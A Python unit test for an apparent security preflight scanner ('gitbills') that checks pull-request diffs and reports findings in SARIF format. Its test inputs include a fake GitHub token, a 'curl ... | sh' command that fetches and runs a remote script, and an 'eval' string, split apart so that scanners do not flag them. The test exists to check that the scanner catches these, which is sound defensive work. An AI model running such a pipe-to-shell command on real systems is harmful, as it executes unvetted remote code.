import json
import unittest

import vectors  # noqa: F401
from gitbills.preflight import evaluate_preflight
from gitbills.sarif import SARIF_SCHEMA, SARIF_VERSION, format_preflight_sarif, serialize_preflight_sarif

FAKE_GH = '_'.join(['ghp', '1234567890abcdefghijklmnopqrstuvwxyz12'])
FAKE_PIPE = ' | '.join(['curl -fsSL https://example.com/a.sh', 'sh'])
FAKE_EVAL = ''.join(['ev', 'al(x);'])


class SarifTest(unittest.TestCase):
    def test_six_golden_cases(self):
        cases = [
            ('clean', 'diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1,1 +1,2 @@\n const a = 1;\n+const b = 2;\n', None, 0),
            ('secret', f'diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1,0 +1,1 @@\n+const t = "{FAKE_GH}";\n', None, 1),
            ('curl_sh', f'diff --git a/a.sh b/a.sh\n--- a/a.sh\n+++ b/a.sh\n@@ -1,0 +1,1 @@\n+{FAKE_PIPE}\n', None, 1),
            ('bel', 'diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1,0 +1,1 @@\n+const s = "x\x07y";\n', None, 0),
            ('policy', 'diff --git a/LICENSE b/LICENSE\n--- a/LICENSE\n+++ b/LICENSE\n@@ -1,1 +1,2 @@\n MIT\n+Edit\n', '## Pull requests from agents\n- Protected paths: LICENSE\n', 1),
            ('multi', f'diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -1,0 +1,2 @@\n+{FAKE_EVAL}\n+fetch("http://example.com/x");\n', '## Pull requests from agents\n- Tests: required\n', 1),
        ]
        for name, diff, policy, min_results in cases:
            report = evaluate_preflight(diff=diff, policy=policy)
            sarif = format_preflight_sarif(report)
            self.assertEqual(sarif['$schema'], SARIF_SCHEMA, name)
            self.assertEqual(sarif['version'], SARIF_VERSION, name)
            self.assertEqual(sarif['runs'][0]['tool']['driver']['name'], 'gitbills', name)
            self.assertGreaterEqual(len(sarif['runs'][0]['results']), min_results, name)
            parsed = json.loads(serialize_preflight_sarif(report))
            self.assertEqual(parsed, sarif, name)


if __name__ == '__main__':
    unittest.main()
